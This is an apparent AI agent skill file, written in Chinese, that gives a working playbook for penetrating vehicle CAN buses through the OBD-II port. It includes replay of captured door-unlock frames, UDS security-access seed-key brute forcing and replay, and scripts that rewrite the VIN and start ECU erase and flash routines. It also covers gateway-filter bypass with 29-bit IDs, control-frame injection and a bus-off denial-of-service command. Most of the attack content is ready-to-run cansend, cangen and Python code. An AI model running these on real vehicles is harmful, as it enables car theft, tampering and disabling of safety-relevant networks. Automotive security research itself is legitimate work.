---
disable-model-invocation: true
name: hs-fujiang-aboutsecurity-skills-hardware-can-bus-attack-skill
description: "CAN 总线与 UDS 诊断渗透｜车载 CAN 总线渗透：OBD-II 接线与 SocketCAN、candump/cansend 抓包重放、UDS（0x10/0x27/0x2E/0x31）、seed-key 逆向、网关绕过与注入。当接触 OBD 口、需读取/重放 CAN 报文、刷写 ECU 或判断诊断防火墙时使用此 Skill。"
metadata:
  tags: "can,总线与,uds,诊断渗透,fujiang,aboutsecurity,skills,hardware,can-bus-attack,skill,md,车载,总线渗透,obd-ii,接线与,socketcan,candump,cansend,抓包重放,0x10"
  category: "fujiang"
---

# CAN 总线与 UDS 诊断渗透

车载总线的攻击面只有四个：**报文重放**（先拿到解锁帧，不必理解协议）、**诊断会话**（UDS 把 ECU 变成可写设备）、**网关过滤**（决定 OBD 口能否打到目标 ECU）、**总线注入**（直接改仪表/灯光/驱动信号）。顺序上必须先确认物理层与波特率，否则后面所有"无响应"都是链路问题而不是安全机制。

## 适用判定

| 信号 | 判定 | 下一步 |
|------|------|--------|
| 物理接触车辆 OBD 口（16 针梯形） | HS-CAN 在 6/14 针 | Phase 1 接线并测终端电阻 |
| `candump can0` 有大量 0x0xx/0x1xx 短 ID 帧 | 500kbps HS-CAN，总线健康 | Phase 2 建基线 |
| `candump` 只有错误帧或 `bus-off` | 波特率不匹配 / 终端电阻缺失 | 回到 Phase 1 |
| 总线出现 `7E0`/`7E8` 或 `18DAxxF1` | 有 UDS 诊断流量在跑 | Phase 3 发诊断请求 |
| 能进 `10 03` 但 `27` 返回 `7F 27 33` | 有安全访问保护 | Phase 4 逆向 seed-key |
| `27 01` 返回 `00 00 00 00` 种子 | 已解锁或未实现安全访问 | 直接 `2E`/`31` |

## 物理层与接口

OBD-II 针脚（ISO 15031-3）与总线参数：

| 针脚 | 定义 | 说明 |
|------|------|------|
| 4 / 5 | 底盘地 / 信号地 | 接一个即可，同电位 |
| 6 / 14 | CAN-H / CAN-L | HS-CAN，500kbps 最常见 |
| 3 / 11 | MS-CAN + / - | Ford 中速 125kbps |
| 1 | SW-CAN / GMLAN | GM 单线 CAN，需专用收发器 |
| 7 / 15 | K-line / L-line | 老车 KWP2000 |
| 16 | +12V 常电 | 给分析仪供电 |

CAN-FD 新平台用 500k 仲裁段 + 2M/5M 数据段，配置时必须同时给 `dbitrate` 与 `fd on`，否则 FD 帧被截断。

```bash
# 内核模块：CAN 核心 + 常见 USB 适配器驱动
sudo modprobe can can_raw vcan
sudo modprobe gs_usb        # CANable / candleLight
sudo modprobe peak_usb      # PCAN-USB

# 拉起 500k 高速 CAN（改速率必须先 down；老 iproute2 支持一行式）
sudo ip link set can0 down
sudo ip link set can0 type can bitrate 500000
sudo ip link set can0 up
ip -details -statistics link show can0

# 一行式等价写法（部分发行版 iproute2 版本仍可用）
sudo ip link set can0 up type can bitrate 500000

# 125k 车身 CAN / CAN-FD
sudo ip link set can1 type can bitrate 125000
sudo ip link set can0 type can bitrate 500000 dbitrate 2000000 fd on
```

判据：
- `ip -details link show can0` 显示 `state ERROR-ACTIVE` 且 `bitrate 500000` -> 链路正常。
- `candump can0` 一秒内出现几十到上千帧 -> 波特率正确。
- 出现 `state BUS-OFF` 或大量 error frame -> 先测 6-14 电阻（断电应约 60Ω）。

## 决策树

```text
接入 OBD
├─ 链路层
│   ├─ candump 有正常帧 -> 波特率对，进基线
│   ├─ 只有 error frame -> 换 250k/125k 试；量 6-14 电阻（约 60Ω）
│   └─ 完全无帧 -> 点火打到 ON；查 16 针供电；再试 CAN-FD 参数
├─ 诊断可达性
│   ├─ cansend 7DF#020100... 有 7E8 回复 -> 网关放行，直接 UDS
│   ├─ 无回复但总线上有别的诊断流量 -> 抄现成 ID 重放
│   └─ 完全无诊断响应 -> 网关过滤，进 Phase 6
├─ 安全访问
│   ├─ 27 01 返回 0000 -> 已解锁，直接 2E/31
│   ├─ 种子固定（两次相同）-> 重放历史 27 02 帧
│   ├─ 种子随机 + 有抓包 -> 找算法，进 Phase 4
│   └─ 种子随机 + 无抓包 -> 2 字节可穷举，注意 0x36 次数锁
└─ 目标动作
    ├─ 只读数据 -> 22 DID / 19 DTC
    ├─ 改配置 -> 2E 写 DID（需扩展会话 + 已解锁）
    ├─ 执行动作 -> 31 例程
    └─ 刷写 -> 10 02 -> 27 -> 31 FF00 擦除 -> 34/36/37
```

## Phase 1: 链路建立与报文基线

先抓 60 秒稳定基线，记录周期性报文（ID 与周期）与事件型报文（开门、踩刹车时突增的 ID）。后续判断"哪一帧是解锁帧"完全依赖这份基线。

```bash
candump can0                       # 实时看
candump -ta -l can0                # 带绝对时间戳并落盘 candump-*.log
candump -L can0 > trace.log        # 生成可被 canplayer 重放的格式
candump can0,7E0:7FF                # 只看诊断 ID 段（11 位）
cansniffer can0 -c                 # 只显示变化字节，突出事件帧
canbusload can0@500000             # 总线负载
cansend can0 123#DEADBEEF          # 自测：确认自己发的帧能上总线
```

判据：
- `cansniffer -c` 中某 ID 的某字节在按车门/踩刹车时变化 -> 该 ID 承载对应车身信号。
- `candump` 出现 `7E8#06 50 03 ...` -> 总线上有诊断会话，可复用其参数。
- `cansend` 的帧在 `candump` 回环可见但其他节点无反应 -> 帧格式正确、业务 ID 不对。

## Phase 2: 重放与事件关联

重放性价比最高：锁车/解锁、诊断解锁、保养复位大多是幂等的固定帧。抓包必须用 `-L` 保留原始时间间隔，`canplayer` 才能还原时序。

```bash
# 重放一次 / 循环重放
canplayer -I trace.log -l 1
canplayer -I trace.log -l 0

# 已知解锁帧时直接单帧重放
cansend can0 3C0#0000000000000001
cansend can0 3C0#0000000000000000

# 模拟长按：每 200ms 一次
while true; do cansend can0 3C0#0100000000000000; sleep 0.2; done
```

判据：
- 重放后车锁动作/仪表变化 -> 该帧为有效控制帧。
- 重放无效但 `cansniffer` 显示该 ID 数值确实在变 -> 帧里带滚动计数与校验，需按规律递增并重算校验和。
- `canplayer` 报解析失败 -> 日志不是 `-L` 格式（`candump -ta` 的文本格式与 `-L` 不同）。

## Phase 3: UDS 诊断

UDS（ISO 14229）把 ECU 暴露成可读写设备，走 ISO-TP（ISO 15765-2）：单帧最多 7 字节，更长的请求必须"首帧 → 等流控帧 → 连续帧"，所以手工 `cansend` 只适合短请求。

```bash
# 功能寻址广播（0x7DF -> 各 ECU 从 0x7E8 起应答）
cansend can0 7DF#0201000000000000      # 10 01 默认会话
cansend can0 7DF#0203000000000000      # 3E 00 保活

# 物理寻址到发动机 ECU（7E0 -> 7E8）
cansend can0 7E0#0210030000000000      # 10 03 扩展会话
cansend can0 7E0#0227010000000000      # 27 01 请求种子
cansend can0 7E0#0627021122334400      # 27 02 送 4 字节密钥
cansend can0 7E0#052EF19041420000      # 2E F1 90 写 DID

# 29 位寻址（网关常只放行 29 位诊断）
cansend can0 18DB33F1#0210030000000000
cansend can0 18DA10F1#0210030000000000

# ISO-TP 多帧（isotpsend 自动加分帧，stdin 只给 UDS 原始字节）
printf '\x2e\xf1\x90\x4c\x53\x56\x41\x41' | isotpsend -s 7E0 -d 7E8 can0
isotprecv -s 7E8 -d 7E0 can0
```

```python
# udsoncan 处理多帧、0x78 pending 与超时重试
import can, isotp, udsoncan
from udsoncan.client import Client
from udsoncan.connections import PythonIsoTpConnection

bus   = can.interface.Bus(channel="can0", bustype="socketcan")
stack = isotp.CanStack(bus=bus, params={"blocksize": 8, "stmin": 1},
                       address=isotp.Address(isotp.AddressingMode.Normal_11bits,
                                             txid=0x7E0, rxid=0x7E8))
with Client(PythonIsoTpConnection(stack), request_timeout=3) as c:
    print(c.change_session(0x03))                  # 10 03
    print(c.read_data_by_identifier(0xF190))       # 22 F1 90 VIN
    print(c.start_routine(0x0203))                 # 31 01 02 03
    print(c.write_data_by_identifier(0xF190, b"LSVAA4180E2000001"))
    c.tester_present()                             # 3E 00
```

| 服务 | 请求 | 肯定响应 | 说明 |
|------|------|----------|------|
| 0x10 会话控制 | `10 03` | `50 03 ...` | 01 默认 / 02 编程 / 03 扩展 |
| 0x27 安全访问 | `27 01` -> `67 01 <seed>` | `67 02` | 奇数子功能取种子，偶数送密钥 |
| 0x22 读数据 | `22 F1 90` | `62 F1 90 <data>` | VIN/零件号/里程 |
| 0x2E 写数据 | `2E F1 90 <data>` | `6E F1 90` | 需扩展会话 + 已解锁 |
| 0x31 例程 | `31 01 FF00` | `71 01 FF00 ...` | 01 启动 / 02 停止 / 03 查结果 |
| 0x3E 保活 | `3E 00` | `7E 00` | S3 会话 5 秒超时 |
| 0x19 读 DTC | `19 02 FF` | `59 02 ...` | 故障码清单 |
| 0x28 / 0x85 | `28 03 01` / `85 02` | `68 03` / `C5 02` | 刷写时静默其他 ECU、关 DTC |
| 0x34/36/37 | `34 ...` | `74 ...` | 下载/传数据/退出传输 |

判据：
- `7E8#...50 03` -> 扩展会话已进，后续 `27`/`2E` 才有效。
- `7F 27 33` -> 安全访问拒绝；`7F xx 78` -> 结果稍后给，必须继续等。
- 请求帧已发出但零响应 -> 网关未路由该 DID，或该 ECU 不在本段总线。

## Phase 4: seed-key 逆向

`0x27` 的本质是"ECU 出题、你交答案"。第一步不是猜算法，而是判断**种子是否固定**（同一会话连取两次对比）。

```bash
# 连取两次种子，对比是否相同
cansend can0 7E0#0227010000000000 ; timeout 1 candump can0,7E8:7E8
cansend can0 7E0#0227010000000000 ; timeout 1 candump can0,7E8:7E8
```

```python
# 采集 seed/key 对，验证候选算法
import can, isotp, udsoncan
from udsoncan.client import Client
from udsoncan.connections import PythonIsoTpConnection
from udsoncan import services

bus   = can.interface.Bus(channel="can0", bustype="socketcan")
stack = isotp.CanStack(bus=bus, params={"blocksize": 8, "stmin": 1},
                       address=isotp.Address(isotp.AddressingMode.Normal_11bits,
                                             txid=0x7E0, rxid=0x7E8))
with Client(PythonIsoTpConnection(stack), request_timeout=3) as c:
    c.change_session(0x03)
    r = c.send_request(udsoncan.Request(services.SecurityAccess, subfunction=0x01))
    seed = r.service_data.seed
    key  = bytes([b ^ 0x5A for b in seed])          # 换成候选算法
    print("seed", seed.hex(), "key", key.hex())
    r2 = c.send_request(udsoncan.Request(services.SecurityAccess, subfunction=0x02, data=key))
    print("unlocked:", r2.positive)
```

| 方法 | 适用 | 做法 |
|------|------|------|
| 重放 | 种子固定 | 直接重发历史 `27 02` 帧 |
| 穷举 | 密钥 2 字节（65536） | 每次失败后重进会话并等 `0x37` 延时结束 |
| 线性拟合 | 密钥 ≤4 字节 | 采 20 组种子/密钥，试 XOR 常量、字节序翻转、`key = a*seed+b` |
| 固件逆向 | 有 ECU 固件/刷写包 | 搜 `27 02` 处理函数与 key 查表 |

判据：
- `67 02` -> 解锁成功，立刻做目标操作（会话很快超时）。
- `7F 27 35` 密钥错；`7F 27 36` 尝试次数超限；`7F 27 37` 延时未到。
- 连续 3 次错后必须退会话/断电等延时，穷举脚本必须实现该复位逻辑。

## Phase 5: 写 DID 与例程执行

写 DID 前必须同时满足：扩展会话、安全访问已解锁、数据长度与 DID 定义一致（长度错直接 `7F 2E 13`）。

```bash
# 会话 + 解锁 + 写 DID
cansend can0 7E0#0210030000000000
cansend can0 7E0#0227010000000000
cansend can0 7E0#0627021122334400
cansend can0 7E0#052EF19041420000

# 例程：启动 / 停止 / 查结果
cansend can0 7E0#0431010203000000
cansend can0 7E0#0431020203000000
cansend can0 7E0#0331030203000000

# 刷写前置：静默其他 ECU + 关 DTC + 编程会话 + 擦除例程
cansend can0 7E0#0328010000000000
cansend can0 7E0#0285000000000000
cansend can0 7E0#043101FF000000
```

判据：
- `6E F1 90` -> 写入成功；断电重启后 `22 F1 90` 回读一致才算持久化。
- `71 03 ... 00` -> 例程结果通过；`71 01` 只代表启动成功。
- `7F 2E 22`（conditionsNotCorrect）-> 车速/点火/发动机状态不满足，通常要求 IG-ON 且熄火。

## Phase 6: 网关过滤绕过与总线注入

OBD 口到目标 ECU 之间通常有中央网关，只转发路由表内的 ID。绕过思路不是"破解网关"，而是换路径或用网关放行的 ID 承载请求。

```bash
# 1) 功能寻址广播，多数网关放行 7DF
cansend can0 7DF#0210030000000000

# 2) 29 位变体绕过按 11 位做的白名单
cansend can0 18DB33F1#0210030000000000
cansend can0 18DA10F1#0210030000000000

# 3) 注入控制帧（ID 需按车型基线替换）
cansend can0 3D1#00000000FF000000
cangen can0 -g 5 -I 3D1 -D i -L 8

# 4) 总线级 DoS 验证（持续显性位使其他节点 bus-off）
cangen can0 -g 1 -I 000 -D r -L 8
```

判据：
- `7DF` 广播收到多个 `7Ex` 回复 -> 网关放行诊断，目标 ECU 在路由表内。
- 只有 29 位请求有回复 -> 网关按 11 位 ID 过滤，后续统一用 `18DA<target>F1`。
- `candump` 出现 `bus-off` 且节点失联 -> 注入生效，该段无总线 guardian。

## 载荷速查

| 场景 | 载荷/命令 | 说明 |
|------|-----------|------|
| 建链 | `ip link set can0 type can bitrate 500000` | 改速率必须先 down |
| 抓包 | `candump -ta -l can0` | 带时间戳落盘 |
| 重放 | `canplayer -I trace.log -l 1` | 日志须为 `-L` 格式 |
| 单帧 | `cansend can0 7E0#0210030000000000` | 8 字节 = 16 hex |
| 解锁 | `27 01` / `27 02 <key>` | 奇取种子偶送密钥 |
| 刷写 | `31 01 FF00` -> `34`/`36`/`37` | 擦除后下载传输 |

## 常见坑与误判

- **终端电阻**：总线两端各 120Ω，OBD 口断电测 6-14 应约 60Ω；多接一个拉到 40Ω 会让通信时通时断，易误判为"线材差"。
- **波特率不匹配**：250k 与 500k 混用表现为大量 error frame 而非干净的无响应；`ip -s link` 的 errors 增长是最直接证据。
- **CAN-FD 未开**：必须 `dbitrate` + `fd on`，否则 FD 帧被截断；老版 `candump` 对 BRS/ESI 标志显示不全。
- **单线 CAN**：GM 的 SW-CAN 在 1 针、Ford MS-CAN 在 3/11 针，用 6/14 永远抓不到车身帧。
- **诊断防火墙**：网关不放行的 ID 表现为"帧发出去了但零响应"，不要误判为 ECU 不支持该服务。
- **点火状态**：多数 ECU 只在 IG-ON 甚至发动机运行时响应诊断，ACC 档静默；刷写还要求车速为 0。
- **手工发长帧**：超过 7 字节必须走首帧+流控帧+连续帧，直接 `cansend` 会被丢弃，用 `isotpsend`。
- **会话超时**：S3 默认 5 秒，长脚本要周期 `3E 00`，否则中途 `7F xx 7F`。

## 与其他 Skill 的衔接

- 前置：`firmware-analysis`（ECU/网关固件里可直接定位 seed-key 算法与 DID 表）、`ot-ics-attack`（现场总线报文语义分析思路通用）。
- 后续：网关带以太网/DoIP 时接 `internal-recon`；车机 Android 侧接 `android-app-pentesting`；T-Box 有 4G 后台时接 `cloud-metadata`、`oss-bucket-exploit`。
- 横向：`report-generate`（车联网报告需附报文证据与复现步骤）。

## 参考

- ISO 15765-2（ISO-TP 分帧与流控）、ISO 14229-1（UDS 服务与 NRC 定义）
- can-utils 手册与 python-can/udsoncan 文档；OBD-II 针脚定义 ISO 15031-3
